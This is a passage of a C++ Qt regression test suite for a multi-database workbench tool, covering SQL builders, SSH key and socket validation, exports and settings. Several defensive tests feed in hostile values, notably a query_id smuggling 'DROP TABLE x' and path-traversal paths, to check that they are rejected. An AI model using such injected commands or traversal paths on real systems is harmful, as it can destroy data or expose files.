    // BM8: ER INHERITS clause, FK JOIN SQL generator, case-insensitive FK target lookup
    {
        QCOMPARE(quesail::er::buildPostgresTableInheritsClause({QStringLiteral("public.base_events")}, QStringLiteral("public.audit_events")),
                 QStringLiteral("INHERITS (\"public\".\"base_events\")"));

        quesail::er::Project proj;
        proj.driver = quesail::DatabaseKind::PostgreSQL;

        quesail::TableDefinition usersDef;
        usersDef.node.schema = QStringLiteral("public");
        usersDef.node.object = QStringLiteral("users");
        quesail::TableColumn uId; uId.name = QStringLiteral("id"); uId.primaryKey = 1;
        usersDef.columns.append(uId);
        const auto uid = proj.add(usersDef, true);

        quesail::TableDefinition ordersDef;
        ordersDef.node.schema = QStringLiteral("public");
        ordersDef.node.object = QStringLiteral("orders");
        quesail::TableColumn oId; oId.name = QStringLiteral("id"); oId.primaryKey = 1;
        quesail::TableColumn oUid; oUid.name = QStringLiteral("user_id");
        ordersDef.columns = {oId, oUid};
        quesail::TableObject fk;
        fk.kind = quesail::TableObjectKind::ForeignKey;
        fk.columns = {QStringLiteral("user_id")};
        fk.referenceTable = QStringLiteral("USERS");
        fk.referenceColumns = {QStringLiteral("id")};
        ordersDef.objects.append(fk);
        const auto oid = proj.add(ordersDef, true);

        const QString joinSql = quesail::er::generateErJoinSelectSql(proj, {oid, uid}, true);
        QVERIFY(joinSql.contains(QStringLiteral("INNER JOIN \"public\".\"users\"")));
        QVERIFY(joinSql.contains(QStringLiteral("\"user_id\" = u.\"id\"")));
        QCOMPARE(quesail::er::resolveErRelationTargetEntityIndex(proj, QStringLiteral("PUBLIC"), QStringLiteral("USERS")), 0);
    }

    // BM9 & BM10 & BM11: SSH key inspection, known_hosts, Unix socket, Mongo TLS CA, Snowflake keypair, OpenAI URL
    {
        const QString pkcs8Unenc = QStringLiteral("-----BEGIN PRIVATE KEY-----\nMIIBVQIBADANBgkqhkiG9w0B\n-----END PRIVATE KEY-----");
        const auto keyInfo = quesail::inspectSshPrivateKeyPem(pkcs8Unenc);
        QVERIFY(keyInfo.validPem);
        QVERIFY(!keyInfo.encrypted);

        const QString kh = QStringLiteral("# comment\ndb.example.com ssh-ed25519 AAAA\n[bastion.internal]:2222 ssh-ed25519 BBBB\n");
        QVERIFY(quesail::knownHostsContainsServerEntry(kh, QStringLiteral("DB.EXAMPLE.COM"), 22));
        QVERIFY(quesail::knownHostsContainsServerEntry(kh, QStringLiteral("bastion.internal"), 2222));

        const auto sock = quesail::validateMysqlUnixSocketEndpoint(QStringLiteral("/opt/homebrew/var/mysql/mysql.sock"), true);
        QVERIFY(sock.valid);
        QVERIFY(sock.passwordlessAllowed);
        QVERIFY(!quesail::defaultMysqlUnixSocketCandidates().isEmpty());

        const QString mongoUri = quesail::buildMongoTlsCaUriQuery(QStringLiteral("/etc/ssl/rds-ca.pem"));
        QVERIFY(mongoUri.startsWith(QStringLiteral("tls=true&tlsCAFile=%2Fetc%2Fssl%2Frds-ca.pem")));

        const auto sf = quesail::validateSnowflakeKeyPairAuthOptions(QStringLiteral("xy12345.us-east-1"), QStringLiteral("svc_bi"), QStringLiteral("/keys/rsa_key.p8"));
        QVERIFY(sf.valid);
        QCOMPARE(sf.authenticator, QStringLiteral("SNOWFLAKE_JWT"));

        const auto aiPlan = quesail::resolveOpenAiCompatibleRequestUrl(QStringLiteral("http://127.0.0.1:1234/v1/"), QStringLiteral("/v1/models"));
        QVERIFY(aiPlan.valid);
        QVERIFY(aiPlan.bypassSystemProxy);
        QCOMPARE(aiPlan.resolvedUrl, QStringLiteral("http://127.0.0.1:1234/v1/models"));
    }

    // BM12 & BM13 & BM14 & BM15: Large SQL plan, statement span, connection reorder/group/quick-switch, paths, row band, settings
    {
        const auto bigPlan = quesail::planLargeSqlScriptExecution(10LL * 1024 * 1024, 15000);
        QCOMPARE(bigPlan.batchStatementCount, 500);
        QVERIFY(bigPlan.disablePerStatementUiEcho);
        QVERIFY(bigPlan.disableLiveEditorFolding);

        const QStringList reordered = quesail::reorderConnectionIds(
            {QStringLiteral("c1"), QStringLiteral("c2"), QStringLiteral("c3")}, QStringLiteral("c3"), 0);
        QCOMPARE(reordered, QStringList({QStringLiteral("c3"), QStringLiteral("c1"), QStringLiteral("c2")}));

        QVector<quesail::ConnectionSidebarEntry> entries{
            {QStringLiteral("1"), QStringLiteral("Orders DB"), QStringLiteral("Prod"), QStringLiteral("pg.prod"), QStringLiteral("PostgreSQL"), 1},
            {QStringLiteral("2"), QStringLiteral("Local Scratch"), QString(), QStringLiteral("127.0.0.1"), QStringLiteral("SQLite"), 0},
            {QStringLiteral("3"), QStringLiteral("Analytics"), QStringLiteral("BI"), QStringLiteral("ch.prod"), QStringLiteral("ClickHouse"), 2},
        };
        const auto grouped = quesail::groupAndSortConnections(entries);
        QCOMPARE(grouped.first().group, QStringLiteral("BI"));
        QCOMPARE(grouped.last().group, QString());

        const auto quick = quesail::rankConnectionsForQuickSwitch(entries, QStringLiteral("ord"), {QStringLiteral("1")}, 5);
        QVERIFY(!quick.isEmpty());
        QCOMPARE(quick.first().id, QStringLiteral("1"));

        QCOMPARE(quesail::ui::computeAlternatingRowGroupBand(0, 3), 0);
        QCOMPARE(quesail::ui::computeAlternatingRowGroupBand(3, 3), 1);
        QCOMPARE(quesail::ui::computeAlternatingRowGroupBand(6, 3), 0);
    }
}

void WorkbenchRegressionTest::testSprintBMBugFixesAndRegressions() {
    // Regression BM1: Out-of-bounds/empty grid CSV selection returns empty safely; impossible dates rejected
    {
        QCOMPARE(quesail::formatGridSelectionAsCsvSafely(
                     {QStringLiteral("a")}, {{QStringLiteral("1")}}, {99, -1}, {0}, true),
                 QString());
        QCOMPARE(quesail::formatGridSelectionAsCsvSafely(
                     {QStringLiteral("a")}, {}, {0}, {0}, true),
                 QString());

        bool valid = true;
        QCOMPARE(quesail::formatExportTemporalCellThreadSafe(2026, 4, 31, -1, -1, -1, &valid), QString());
        QVERIFY(!valid);
        valid = true;
        QCOMPARE(quesail::formatExportTemporalCellThreadSafe(2025, 2, 29, -1, -1, -1, &valid), QString());
        QVERIFY(!valid);
    }

    // Regression BM2 & BM5 & BM6: Reject older pg_dump; reject empty/control ClickHouse query_id; reject unsafe DuckDB S3 endpoint
    {
        const auto badPg = quesail::validatePgDumpVersionCompatibility(16, 17);
        QVERIFY(!badPg.compatible);

        bool chThrew = false;
        try {
            (void)quesail::buildClickHouseKillQuerySql(QStringLiteral("q1\nDROP TABLE x"));
        } catch (const std::exception &) {
            chThrew = true;
        }
        QVERIFY(chThrew);

        bool duckThrew = false;
        try {
            quesail::DuckDbS3EndpointSpec badS3;
            badS3.secretName = QStringLiteral("s3_bad");
            badS3.endpoint = QStringLiteral("user@s3.internal");
            (void)quesail::buildDuckDbS3SecretSql(badS3);
        } catch (const std::exception &) {
            duckThrew = true;
        }
        QVERIFY(duckThrew);
    }

    // Regression BM3 & BM4 & BM7 & BM8: ClickHouse empty WHERE rejected; Redis glob escaped; Kingbase reserved keyword quoted; ER self-inherit rejected
    {
        bool chUpdateThrew = false;
        try {
            (void)quesail::buildClickHouseAlterUpdateSql(
                QStringLiteral("db"), QStringLiteral("tbl"), {{QStringLiteral("a"), QStringLiteral("1")}}, QString());
        } catch (const std::exception &) {
            chUpdateThrew = true;
        }
        QVERIFY(chUpdateThrew);

        QCOMPARE(quesail::buildRedisKeyFilterPattern(QStringLiteral("user:*?[a]"), quesail::RedisKeyFilterMode::Contains),
                 QStringLiteral("*user:\\*\\?\\[a\\]*"));

        quesail::TableColumn reservedCol;
        reservedCol.name = QStringLiteral("column");
        reservedCol.type = QStringLiteral("VARCHAR(20)");
        const QStringList kbReserved = quesail::buildKingbaseAddColumnStatements(
            QString(), QStringLiteral("table"), reservedCol);
        QVERIFY(!kbReserved.isEmpty());
        QVERIFY(kbReserved.first().startsWith(QStringLiteral("ALTER TABLE \"table\" ADD COLUMN \"column\"")));

        QString err;
        QCOMPARE(quesail::er::buildPostgresTableInheritsClause(
                     {QStringLiteral("public.orders")}, QStringLiteral("public.orders"), &err),
                 QString());
        QVERIFY(!err.isEmpty());
    }

    // Regression BM9 & BM10 & BM12: OpenSSH none vs encrypted; socket rejects traversal; keep-alive clamps 1s->10s; CLI escaping round-trip; trailing ';' span
    {
        // Base64 of "openssh-key-v1\0" (15) + "\0\0\0\x04" + "none" (4) = 23 bytes
        const QByteArray rawUnenc = QByteArray("openssh-key-v1\0\0\0\0\x04none", 23);
        const QString pemUnenc = QStringLiteral("-----BEGIN OPENSSH PRIVATE KEY-----\n%1\n-----END OPENSSH PRIVATE KEY-----")
                                     .arg(QString::fromLatin1(rawUnenc.toBase64()));
        const auto infoUnenc = quesail::inspectSshPrivateKeyPem(pemUnenc);
        QVERIFY(infoUnenc.validPem);
        QVERIFY(!infoUnenc.encrypted);

        QVERIFY(!quesail::validateMysqlUnixSocketEndpoint(QStringLiteral("relative/mysql.sock")).valid);
        QVERIFY(!quesail::validateMysqlUnixSocketEndpoint(QStringLiteral("/tmp/../etc/mysql.sock")).valid);
        QCOMPARE(quesail::normalizeKeepAliveIntervalSeconds(1), 10);
        QCOMPARE(quesail::normalizeKeepAliveIntervalSeconds(0), 0);

        const QString escapedVal = quesail::formatEscapedCliConnectionParamValue(QStringLiteral("a|b=c\\d"));
        const auto parsedCli = quesail::parseEscapedCliConnectionParams(
            QStringLiteral("host=localhost|secret_hint=%1").arg(escapedVal));
        QCOMPARE(parsedCli.value(QStringLiteral("secret_hint")), QStringLiteral("a|b=c\\d"));

        const QString script = QStringLiteral("SELECT 'a;b' FROM t WHERE x = 1;  \n");
        const auto span = quesail::resolveCurrentStatementSpanWithTrailingSemicolon(script, script.size());
        QVERIFY(span.valid);
        QCOMPARE(script.mid(span.start, span.length), QStringLiteral("SELECT 'a;b' FROM t WHERE x = 1"));
    }

    // Regression BM14 & BM15: Volatile Cache dir rejected; original opened path preserved; fetchSize=0 round-trips without becoming 1
    {
        QCOMPARE(quesail::ui::resolveOpenedSqlFileSavePath(
                     QStringLiteral("/Users/dev/scripts/test.sql"),
                     QStringLiteral("/tmp/quesail_work_123.sql")),
                 QStringLiteral("/Users/dev/scripts/test.sql"));
        QVERIFY(quesail::ui::isVolatileCacheDirectoryPath(QStringLiteral("/Users/dev/Library/Caches/Quesail/queries")));
        QCOMPARE(quesail::ui::resolvePersistentQueryStorageDir(
                     QStringLiteral("/Users/dev/Library/Caches/Quesail/queries"),
                     QStringLiteral("/Users/dev/Library/Application Support/Quesail")),
                 QStringLiteral("/Users/dev/Library/Application Support/Quesail/saved_queries"));

        ApplicationSettings s;
        s.lastFileDialogDirectory = QStringLiteral("/Users/dev/exports");
        s.defaultResultFetchSize = 0;
        s.disableBackgroundMetadataQueries = true;
        s.autoCloseConnectionOnLastTabClose = true;
        s.displayBinaryAsHex = true;
        s.gridAlternatingRowGroupSize = 5;

        const QByteArray json = exportSanitizedSettingsBundle(s);
        ApplicationSettings restored;
        restored.defaultResultFetchSize = 1;
        QString err;
        QVERIFY(importSanitizedSettingsBundle(json, restored, &err));
        QCOMPARE(restored.lastFileDialogDirectory, QStringLiteral("/Users/dev/exports"));
        QCOMPARE(restored.defaultResultFetchSize, 0);
        QVERIFY(restored.disableBackgroundMetadataQueries);
        QVERIFY(restored.autoCloseConnectionOnLastTabClose);
        QVERIFY(restored.displayBinaryAsHex);
        QCOMPARE(restored.gridAlternatingRowGroupSize, 5);
    }
}

void WorkbenchRegressionTest::testSprintBNFeatures() {
    // BN1 & BN2: Export row limits, JSONB SQL literal, CSV array style, staging commit, RFC-4180 CSV integrity audit
    {
        QCOMPARE(quesail::buildExportRowLimitClause(quesail::DatabaseKind::MySQL, 500),
                 QStringLiteral("LIMIT 500"));
        QCOMPARE(quesail::buildExportRowLimitClause(quesail::DatabaseKind::SQLServer, 250),
                 QStringLiteral("TOP 250"));
        QCOMPARE(quesail::buildExportRowLimitClause(quesail::DatabaseKind::Oracle, 100),
                 QStringLiteral("FETCH FIRST 100 ROWS ONLY"));

        QCOMPARE(quesail::formatPostgresJsonbSqlLiteral(QStringLiteral("{\"a\":\"it's ok\"}")),
                 QStringLiteral("'{\"a\":\"it''s ok\"}'::jsonb"));
        QCOMPARE(quesail::formatPostgresJsonbSqlLiteral(QVariant()),
                 QStringLiteral("NULL::jsonb"));

        QCOMPARE(quesail::formatArrayValueForCsvExport(QStringLiteral("{foo,bar}"), quesail::CsvArrayExportStyle::SquareBrackets),
                 QStringLiteral("[foo,bar]"));
        QCOMPARE(quesail::formatArrayValueForCsvExport(QStringLiteral("[foo,bar]"), quesail::CsvArrayExportStyle::BareCsv),
                 QStringLiteral("foo,bar"));
        QVERIFY(quesail::shouldCommitExportStagingFile(true, 1024, false));

        const QString csv = QStringLiteral("id,note\r\n1,\"hello\nworld\"\r\n\r\n2,\"quoted \"\"x\"\"\"\r\n");
        const auto audit = quesail::auditCsvRecordStreamIntegrity(csv);
        QVERIFY(audit.consistent);
        QCOMPARE(audit.parsedRows, qint64(3));
        QCOMPARE(audit.skippedBlankRows, qint64(1));
        QCOMPARE(audit.malformedQuoteRows, qint64(0));
    }

    // BN3 & BN4: Named query params ignoring PG ::casts; production manual commit; non-fatal server warnings
    {
        const QString pgSql = QStringLiteral(
            "SELECT id::bigint, payload::jsonb, :user_id AS uid "
            "FROM events WHERE org_id = :org_id AND note <> ':ignored' /* :in_comment */");
        QCOMPARE(quesail::extractNamedQueryParamsIgnoringPgCasts(pgSql),
                 QStringList({QStringLiteral("user_id"), QStringLiteral("org_id")}));

        QVERIFY(quesail::enforceProductionDefaultCommitMode(quesail::ConnectionEnvironment::Production) ==
                quesail::TransactionCommitMode::ManualCommit);
        QVERIFY(quesail::enforceProductionDefaultCommitMode(quesail::ConnectionEnvironment::Development) ==
                quesail::TransactionCommitMode::AutoCommit);

        const auto warnings = quesail::extractServerExecutionWarnings(
            quesail::DatabaseKind::Oracle,
            {QStringLiteral("ORA-24344: success with compilation error"), QStringLiteral("WARNING: partial result")});
        QCOMPARE(warnings.size(), 2);
        QCOMPARE(warnings.at(0).code, QStringLiteral("ORA-24344"));
        QVERIFY(warnings.at(0).nonFatal);
    }

    // BN5 & BN6: PG TOAST storage, SQLite composite FK & PK, MySQL 8 DESC index, MariaDB VECTOR, PG function drop/recreate & SchemaDiff CLI
    {
        QCOMPARE(quesail::buildPostgresAlterColumnStorageSql(
                     QStringLiteral("public"), QStringLiteral("docs"), QStringLiteral("body"), quesail::PostgresToastStorage::External),
                 QStringLiteral("ALTER TABLE \"public\".\"docs\" ALTER COLUMN \"body\" SET STORAGE EXTERNAL;"));

        const QVector<quesail::SqliteForeignKeyPragmaRow> fkRows{
            {0, 1, QStringLiteral("tenants"), QStringLiteral("org_id"), QStringLiteral("id"), QStringLiteral("CASCADE"), QStringLiteral("RESTRICT")},
            {0, 0, QStringLiteral("tenants"), QStringLiteral("region_id"), QStringLiteral("region_id"), QStringLiteral("CASCADE"), QStringLiteral("RESTRICT")},
        };
        const auto assembledFks = quesail::assembleSqliteCompositeForeignKeys(fkRows);
        QCOMPARE(assembledFks.size(), 1);
        QCOMPARE(assembledFks.at(0).columns, QStringList({QStringLiteral("region_id"), QStringLiteral("org_id")}));
        QCOMPARE(assembledFks.at(0).referenceColumns, QStringList({QStringLiteral("region_id"), QStringLiteral("id")}));

        quesail::TableColumn pk1; pk1.name = QStringLiteral("tenant_id"); pk1.primaryKey = 1;
        quesail::TableColumn pk2; pk2.name = QStringLiteral("item_id"); pk2.primaryKey = 2;
        bool emitInline = true;
        QCOMPARE(quesail::buildSqliteSafePrimaryKeyClause({pk1, pk2}, &emitInline),
                 QStringLiteral("PRIMARY KEY (\"tenant_id\", \"item_id\")"));
        QVERIFY(!emitInline);

        QCOMPARE(quesail::buildMysql8CreateIndexSql(
                     QStringLiteral("shop"), QStringLiteral("orders"), QStringLiteral("idx_created_desc"),
                     {{QStringLiteral("user_id"), false}, {QStringLiteral("created_at"), true}}, false),
                 QStringLiteral("CREATE INDEX `idx_created_desc` ON `shop`.`orders` (`user_id`, `created_at` DESC);"));

        int vecDim = 0;
        QVERIFY(quesail::isMariaDbVectorColumnType(QStringLiteral("VECTOR(1536)"), &vecDim));
        QCOMPARE(vecDim, 1536);
        QVERIFY(quesail::isTableOrViewLikeObjectKind(QStringLiteral("materialized view")));
        QVERIFY(quesail::isTableOrViewLikeObjectKind(QStringLiteral("m")));

        quesail::SchemaDiffCliSpec diffSpec;
        diffSpec.sourceProfile = QStringLiteral("staging_pg");
        diffSpec.targetProfile = QStringLiteral("prod_pg");
        diffSpec.sourceSchema = QStringLiteral("public");
        diffSpec.outputSqlPath = QStringLiteral("/tmp/diff.sql");
        const QStringList cliArgs = quesail::buildSchemaDiffCliArgs(diffSpec);
        QVERIFY(cliArgs.contains(QStringLiteral("--source")));
        QVERIFY(cliArgs.contains(QStringLiteral("--ignore-whitespace")));
    }

    // BN7 & BN8 & BN9 & BN10: Redis TimeSeries & Redisson {}, Mongo fast count & shell XJSON, Firebird & Dameng catalog
    {
        QVERIFY(quesail::isRedisTimeSeriesType(QStringLiteral("TSDB-TYPE")));
        QCOMPARE(quesail::buildRedisTimeSeriesRangeArgs(QStringLiteral("metrics:cpu"), QStringLiteral("-"), QStringLiteral("+"), 100),
                 QStringList({QStringLiteral("TS.RANGE"), QStringLiteral("metrics:cpu"), QStringLiteral("-"), QStringLiteral("+"), QStringLiteral("COUNT"), QStringLiteral("100")}));
        QCOMPARE(quesail::extractRedisClusterHashTag(QStringLiteral("redisson:{orders:v1}:queue")), QStringLiteral("orders:v1"));
        QCOMPARE(quesail::splitRedisKeyTreeSegmentsPreservingHashTags(QStringLiteral("redisson:{orders:v1}:queue")),
                 QStringList({QStringLiteral("redisson"), QStringLiteral("{orders:v1}"), QStringLiteral("queue")}));

        QCOMPARE(quesail::chooseMongoCollectionCountStrategy(QStringLiteral("{}"), 5000000, false),
                 QStringLiteral("estimatedDocumentCount"));
        const QString xjson = quesail::normalizeMongoShellQueryToExtendedJson(
            QStringLiteral("{ _id: ObjectId('507f1f77bcf86cd799439011'), ts: ISODate('2026-01-01T00:00:00Z') }"));
        QVERIFY(xjson.contains(QStringLiteral("{\"$oid\":\"507f1f77bcf86cd799439011\"}")));
        QVERIFY(xjson.contains(QStringLiteral("{\"$date\":\"2026-01-01T00:00:00Z\"}")));

        QVERIFY(quesail::buildFirebirdDomainsCatalogSql(false).contains(QStringLiteral("RDB$FIELDS")));
        QVERIFY(quesail::buildFirebirdViewsCatalogSql(false).contains(QStringLiteral("RDB$VIEW_BLR IS NOT NULL")));

        QVERIFY(quesail::isDamengSystemInternalIndex(QStringLiteral("INDEX33555512"), QString()));
        const QString dmIdxSql = quesail::buildDamengUserIndexesCatalogSql(QStringLiteral("SYSDBA"), QStringLiteral("USERS"));
        QVERIFY(dmIdxSql.contains(QStringLiteral("INDEX_NAME NOT LIKE 'INDEX3355%'")));
    }

    // BN11 & BN12 & BN13 & BN14: Oracle DBLink/objects, OceanBase port adapt, MSSQL states, MySQL 5 auth, SQLite multi-open, PKCS11
    {
        const auto ref = quesail::parseOracleDbLinkTableRef(QStringLiteral("FIN.LEDGER@ERP_PROD.WORLD"));
        QVERIFY(ref.valid);
        QVERIFY(ref.hasDbLink);
        QCOMPARE(ref.schema, QStringLiteral("FIN"));
        QCOMPARE(ref.table, QStringLiteral("LEDGER"));
        QCOMPARE(ref.dbLink, QStringLiteral("ERP_PROD.WORLD"));
        QVERIFY(quesail::buildOracleFastObjectsCatalogSql(QStringLiteral("APP"), QStringLiteral("VIEW")).contains(QStringLiteral("LAST_DDL_TIME")));

        QCOMPARE(quesail::adaptOceanBasePortOnModeSwitch(3306, quesail::DatabaseKind::MySQL, quesail::DatabaseKind::OceanBaseOracle, false), 2881);
        QCOMPARE(quesail::adaptOceanBasePortOnModeSwitch(2881, quesail::DatabaseKind::OceanBase, quesail::DatabaseKind::OceanBaseOracle, true), 2883);
        QCOMPARE(quesail::postgresFallbackMaintenanceDatabases(QString(), QStringLiteral("alice")),
                 QStringList({QStringLiteral("postgres"), QStringLiteral("template1"), QStringLiteral("alice")}));
        QCOMPARE(quesail::classifySqlServerDatabaseState(QStringLiteral("OFFLINE")), quesail::SqlServerDatabaseState::Offline);
        QVERIFY(quesail::isSqlServerDatabaseBrowsable(quesail::SqlServerDatabaseState::Online));

        QVERIFY(quesail::needsLegacyMysqlNativeAuthFallback(QStringLiteral("CLIENT_PLUGIN_AUTH is required")));
        const auto cliPlan = quesail::planCliDatabaseFileOpen(QStringLiteral("/tmp/sample.sqlite"), true);
        QVERIFY(cliPlan.delegateToExistingInstance);
        QCOMPARE(cliPlan.inferredKind, quesail::DatabaseKind::SQLite);

        const QStringList pkcsArgs = quesail::appendSshPkcs11ProviderArgs(
            {QStringLiteral("-N")}, QStringLiteral("/usr/local/lib/opensc-pkcs11.dylib"));
        QCOMPARE(pkcsArgs, QStringList({QStringLiteral("-N"), QStringLiteral("-o"), QStringLiteral("PKCS11Provider=/usr/local/lib/opensc-pkcs11.dylib")}));
    }

    // BN15 & BN16 & BN17 & BN18: Color priority, distinct filter, grouping sep, fit viewport, copy shortcut, bookmarks, dialog clamp
    {
        const QString sanitizedNum = quesail::sanitizeNumericGroupingSeparators(
            QStringLiteral("1") + QChar(0x00A0) + QStringLiteral("234") + QChar(0x202F) + QStringLiteral("567,89"));
        QCOMPARE(sanitizedNum, QStringLiteral("1 234 567,89"));

        const QVector<int> fitted = quesail::ui::computeFitToViewportColumnWidths({400, 400}, 500, 64);
        QCOMPARE(fitted.at(0) + fitted.at(1), 500);
        QCOMPARE(quesail::ui::buildVisibleColumnsProjection(
                     {QStringLiteral("a"), QStringLiteral("b"), QStringLiteral("c")},
                     {QStringLiteral("c"), QStringLiteral("a")}),
                 QStringList({QStringLiteral("a"), QStringLiteral("c")}));

        QCOMPARE(quesail::defaultCopyCellValueShortcut(true), QStringLiteral("Meta+Shift+C"));
        QCOMPARE(quesail::defaultCopyCellValueShortcut(false), QStringLiteral("Ctrl+Shift+C"));

        quesail::ui::TableFilterBookmark b1{QStringLiteral("1"), QStringLiteral("orders"), QStringLiteral("Failed"), QStringLiteral("status='ERR'"), QStringLiteral("id DESC")};
        quesail::ui::TableFilterBookmark b2{QStringLiteral("2"), QStringLiteral("orders"), QStringLiteral("Paid"), QStringLiteral("status='PAID'"), QStringLiteral("id DESC")};
        QVERIFY(quesail::ui::computeTableFilterBookmarkKey(b1) != quesail::ui::computeTableFilterBookmarkKey(b2));
    }
}

void WorkbenchRegressionTest::testSprintBNBugFixesAndRegressions() {
    // Regression BN1 & BN2: JSONB non-null string != NULL::jsonb; failed export blocks commit; unclosed CSV quote detected
    {
        QVERIFY(quesail::formatPostgresJsonbSqlLiteral(QStringLiteral("{}")) != QStringLiteral("NULL::jsonb"));
        QVERIFY(!quesail::shouldCommitExportStagingFile(false, 1024, true));
        QVERIFY(!quesail::shouldCommitExportStagingFile(true, 0, false));

        const auto badCsv = quesail::auditCsvRecordStreamIntegrity(QStringLiteral("id,name\n1,\"unclosed"));
        QVERIFY(!badCsv.consistent);
        QCOMPARE(badCsv.malformedQuoteRows, qint64(1));
    }

    // Regression BN3 & BN4 & BN5: PG ::cast never parsed as :param; prod explicit override honored; SQLite single AI PK avoids duplicate PK
    {
        QVERIFY(quesail::extractNamedQueryParamsIgnoringPgCasts(
                    QStringLiteral("SELECT '2026-01-01'::date, data::jsonb->'x' FROM logs")).isEmpty());

        QVERIFY(quesail::enforceProductionDefaultCommitMode(
                    quesail::ConnectionEnvironment::Production,
                    quesail::TransactionCommitMode::AutoCommit) == quesail::TransactionCommitMode::AutoCommit);

        quesail::TableColumn aiPk; aiPk.name = QStringLiteral("id"); aiPk.primaryKey = 1; aiPk.autoIncrement = true;
        bool emitInline = false;
        QCOMPARE(quesail::buildSqliteSafePrimaryKeyClause({aiPk}, &emitInline), QString());
        QVERIFY(emitInline);
    }

    // Regression BN6 & BN7 & BN8: PG function OUT param change requires DROP+CREATE; Redisson {} preserved; Redis COMMAND fallback; Mongo 3.x large count
    {
        QVERIFY(quesail::postgresRoutineChangeRequiresDropAndRecreate(
            QStringLiteral("integer"), QStringLiteral("integer"),
            {QStringLiteral("OUT total int")}, {QStringLiteral("OUT total bigint")}));
        QVERIFY(!quesail::postgresRoutineChangeRequiresDropAndRecreate(
            QStringLiteral("INT"), QStringLiteral(" int "),
            {QStringLiteral("OUT x text")}, {QStringLiteral("out x TEXT")}));

        QCOMPARE(quesail::splitRedisKeyTreeSegmentsPreservingHashTags(QStringLiteral("a:{b:c}:d")),
                 QStringList({QStringLiteral("a"), QStringLiteral("{b:c}"), QStringLiteral("d")}));
        QVERIFY(quesail::shouldFallbackFromRedisCommandIntrospection(
            QStringLiteral("ERR wrong number of arguments for 'command' command")));
        QCOMPARE(quesail::chooseMongoCollectionCountStrategy(QString(), 20000000, true),
                 QStringLiteral("fastMetadataCount"));
    }

    // Regression BN12 & BN13 & BN14: '0000-00-00' detected; TDS 8 strict forces trustServerCert=false; PKCS11 rejects traversal
    {
        QVERIFY(quesail::isZeroDatePlaceholder(QStringLiteral("0000-00-00 00:00:00")));
        QVERIFY(!quesail::isZeroDatePlaceholder(QStringLiteral("2026-12-14")));
        QVERIFY(quesail::wrapSqlServerExecProcWithNocount(QStringLiteral("SET NOCOUNT ON;\nEXEC p;"))
                    .count(QStringLiteral("NOCOUNT"), Qt::CaseInsensitive) == 1);
        QVERIFY(!quesail::isSqlServerDatabaseBrowsable(quesail::classifySqlServerDatabaseState(QStringLiteral("OFFLINE"))));

        const auto strictCfg = quesail::normalizeSqlServerEncryptionConfig(QStringLiteral("strict"), true, QStringLiteral("sql.internal"));
        QCOMPARE(strictCfg.encryptMode, QStringLiteral("strict"));
        QVERIFY(!strictCfg.trustServerCertificate);

        QString pkcsErr;
        const QStringList unchanged = quesail::appendSshPkcs11ProviderArgs({}, QStringLiteral("../bad/lib.dylib"), &pkcsErr);
        QVERIFY(unchanged.isEmpty());
        QVERIFY(!pkcsErr.isEmpty());
    }

    // Regression BN15 & BN16 & BN18: Row color priority deterministic; distinct filter search past cap; big JSON truncated; ER focus waits; settings round-trip
    {
        const QVector<quesail::RowColorizationRule> rules{
            {QStringLiteral("r_low"), 20, QStringLiteral("env"), QStringLiteral("prod"), QStringLiteral("infoTint")},
            {QStringLiteral("r_high"), 5, QStringLiteral("env"), QStringLiteral("prod"), QStringLiteral("dangerTint")},
        };
        QCOMPARE(quesail::resolveWinningRowColorToken(rules, {{QStringLiteral("env"), QStringLiteral("prod")}}),
                 QStringLiteral("dangerTint"));

        const auto page = quesail::collectBoundedDistinctColumnValues(
            {QStringLiteral("a1"), QStringLiteral("a2"), QStringLiteral("needle_999")},
            QStringLiteral("needle"), 2);
        QCOMPARE(page.values, QStringList({QStringLiteral("needle_999")}));
        QVERIFY(!page.truncated);

        const auto bigJson = quesail::formatBoundedJsonCellPreview(QString(5000, QLatin1Char('a')), 128);
        QVERIFY(bigJson.truncated);
        QCOMPARE(bigJson.fullByteLength, 5000);
        QCOMPARE(bigJson.previewText.size(), 131);

        quesail::er::Project proj;
        quesail::TableDefinition td; td.node.object = QStringLiteral("invoices");
        proj.add(td, true);
        const auto typingState = quesail::er::updateErDiagramSearchState(proj, QStringLiteral("inv"), false);
        QCOMPARE(typingState.matchedEntityIds.size(), 1);
        QVERIFY(!typingState.shouldFocusViewport);
        const auto confirmState = quesail::er::updateErDiagramSearchState(proj, QStringLiteral("inv"), true);
        QVERIFY(confirmState.shouldFocusViewport);

        const QSize clamped = clampDialogSizeToMonitor(QSize(1920, 1400), QRect(0, 0, 1280, 720));
        QCOMPARE(clamped, QSize(1280, 720));

        ApplicationSettings s;
        s.disableResultDataExport = true;
        s.keepOutputTabsOpenAfterExport = false;
        s.skipInitialDataTypeCatalogRead = true;
        s.showMultiQueryStatisticsPane = false;
        const QByteArray bundle = exportSanitizedSettingsBundle(s);
        ApplicationSettings restored;
        QString err;
        QVERIFY(importSanitizedSettingsBundle(bundle, restored, &err));
        QVERIFY(restored.disableResultDataExport);
        QVERIFY(!restored.keepOutputTabsOpenAfterExport);
        QVERIFY(restored.skipInitialDataTypeCatalogRead);
        QVERIFY(!restored.showMultiQueryStatisticsPane);
    }
}

void WorkbenchRegressionTest::testSprintBOFeatures() {
    // BO1: mariadb-dump order, binary JSON cell encoding, fractional timestamp preservation, filename templates, batch size
    {
        QCOMPARE(quesail::preferredMysqlFamilyDumpBinaries(quesail::DatabaseKind::MariaDB).first(),
                 QStringLiteral("mariadb-dump"));
        QCOMPARE(quesail::preferredMysqlFamilyDumpBinaries(quesail::DatabaseKind::MySQL).first(),
                 QStringLiteral("mysqldump"));

        const QByteArray rawBytes("AB", 2);
        QCOMPARE(quesail::formatBinaryCellForJsonExport(rawBytes, true),
                 QString::fromLatin1(rawBytes.toBase64()));
        QCOMPARE(quesail::formatTimestampPreservingFractionalSeconds(QStringLiteral("2026-12-14T15:30:01.123456Z"), 3),
                 QStringLiteral("2026-12-14 15:30:01.123"));
        QCOMPARE(quesail::expandExportFilenameTemplate(
                     QStringLiteral("${schema}_${table}_${date}.csv"), QStringLiteral("orders"), QStringLiteral("sales"),
                     QStringLiteral("erp"), QStringLiteral("2026-12-14")),
                 QStringLiteral("sales_orders_2026-12-14.csv"));
        QVERIFY(quesail::recommendedMultiRowInsertBatchSize(quesail::DatabaseKind::Redshift, 10) >= 200);
        QVERIFY(quesail::recommendedMultiRowInsertBatchSize(quesail::DatabaseKind::SQLite, 50) <= 20);
    }

    // BO2 & BO3 & BO4: ClickHouse CSV mapping/unwrapping/USE/mTLS, TDengine supertable SQL, MariaDB DELIMITER trigger
    {
        QCOMPARE(quesail::mapCsvInferredTypeToClickHouse(QStringLiteral("string"), true),
